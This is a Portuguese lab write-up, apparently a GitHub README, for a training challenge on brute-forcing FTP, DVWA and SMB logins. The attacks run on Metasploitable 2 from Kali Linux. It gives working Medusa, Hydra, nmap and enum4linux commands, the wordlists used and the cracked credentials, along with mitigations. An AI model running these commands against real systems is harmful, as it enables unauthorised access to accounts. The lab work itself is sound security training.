# 🔐 Desafio DIO: Força Bruta com Kali Linux e Medusa

## 📋 Sobre o Projeto
Ataques de força bruta em ambiente controlado usando Kali Linux contra Metasploitable 2.

## 🖥️ Ambiente

| Máquina | IP |
|---------|-----|
| Kali Linux (Atacante) | 192.168.56.102 |
| Metasploitable 2 (Alvo) | 192.168.56.101 |

**IP do Metasploitable 2:**
<img width="717" height="221" alt="WhatsApp Image 2026-05-10 at 07 27 00" src="https://github.com/user-attachments/assets/35c4faad-669b-4614-ba9f-6579928d60ce" />


**IP do Kali Linux:**
<img width="1031" height="446" alt="WhatsApp Image 2026-05-10 at 07 27 38" src="https://github.com/user-attachments/assets/f4251bed-ff6f-4f60-ab83-8af4f03a00a6" />


---

## 🔬 Teste de Conectividade

**Ping entre as VMs:**
<img width="650" height="551" alt="WhatsApp Image 2026-05-10 at 07 30 40" src="https://github.com/user-attachments/assets/886330dc-c5cb-4f3d-8e34-d2e6c5b3cd9f" />


---

## 🔍 Descoberta de Serviços (Nmap)

nmap -sV -p 21,22,80,139,445 192.168.56.101
Resultado:
<img width="886" height="531" alt="WhatsApp Image 2026-05-10 at 07 37 08" src="https://github.com/user-attachments/assets/a216f428-ec0a-47d4-bf8d-4ce248e4a583" />


Portas encontradas:

21/tcp - FTP (vsftpd 2.3.4)

22/tcp - SSH (OpenSSH 4.7p1)

80/tcp - HTTP (Apache 2.2.8)

139/445/tcp - SMB (Samba 3.X)

🛠️ Wordlists Utilizadas
<img width="414" height="427" alt="WhatsApp Image 2026-05-10 at 07 35 39" src="https://github.com/user-attachments/assets/caaea531-334a-4075-ae88-f72b844eaaf3" />


users.txt: msfadmin, root, admin, user, ftp
passwords.txt: msfadmin, password, 123456, root, admin, toor

## 🚀 Ataques Realizados
## 1️⃣ FTP (Medusa) - Força Bruta
Comando:

medusa -h 192.168.56.101 -U users.txt -P passwords.txt -M ftp -t 4 -f
Resultado:
<img width="1152" height="705" alt="WhatsApp Image 2026-05-10 at 07 46 06" src="https://github.com/user-attachments/assets/8788640d-5466-49b9-b73b-eb56dffe4153" />

✅ Credencial encontrada: msfadmin:msfadmin

## 2️⃣ Web DVWA (Hydra)
O DVWA (Damn Vulnerable Web Application) está rodando na porta 80 do Metasploitable.

Acesso inicial: http://192.168.56.101/dvwa/login.php (admin/password)

Comando Hydra:

hydra -l admin -P passwords.txt 192.168.56.101 http-post-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect." -f
Resultado: admin:root

## 3️⃣ SMB Password Spraying (Medusa)
Enumeração de usuários:

enum4linux -U 192.168.56.101
Password Spraying (mesma senha para vários usuários):

medusa -h 192.168.56.101 -U smb_users.txt -p msfadmin -M smbnt -t 2 -f
Validação do acesso:

smbclient -L //192.168.56.101 -U msfadmin
<img width="1181" height="511" alt="WhatsApp Image 2026-05-10 at 07 50 34" src="https://github.com/user-attachments/assets/fbec8566-5da8-4109-a0c4-5e38a31bc31e" />


✅ Acesso confirmado para usuário msfadmin
✅ Compartilhamentos encontrados: print$, tmp, opt, IPC$, ADMIN$

## 🛡️ Recomendações de Mitigação
Serviço	Vulnerabilidade	Solução
FTP	Credencial padrão msfadmin:msfadmin	Remover usuários padrão, usar SFTP, fail2ban
Web (DVWA)	Sem proteção contra força bruta	CAPTCHA, rate limiting, lockout após tentativas
SMB	Password spraying	Desabilitar SMBv1, políticas de senha forte, MFA

## 📚 Aprendizados
✅ Credenciais padrão continuam sendo um sério risco de segurança

✅ Password spraying é mais silencioso e difícil de detectar

✅ Ferramentas como Medusa e Hydra são eficientes para auditoria

✅ Ambientes isolados (Host-Only) são essenciais para testes seguros

## ⚠️ Aviso Legal
Testes realizados exclusivamente em ambiente controlado (VirtualBox Host-Only) para fins educacionais. As técnicas aqui demonstradas não devem ser aplicadas em sistemas sem autorização expressa do proprietário.

## 👨‍💻 Autor
GitHub: @OWillMatheuz
DIO: Desafio concluído em 10/05/2026
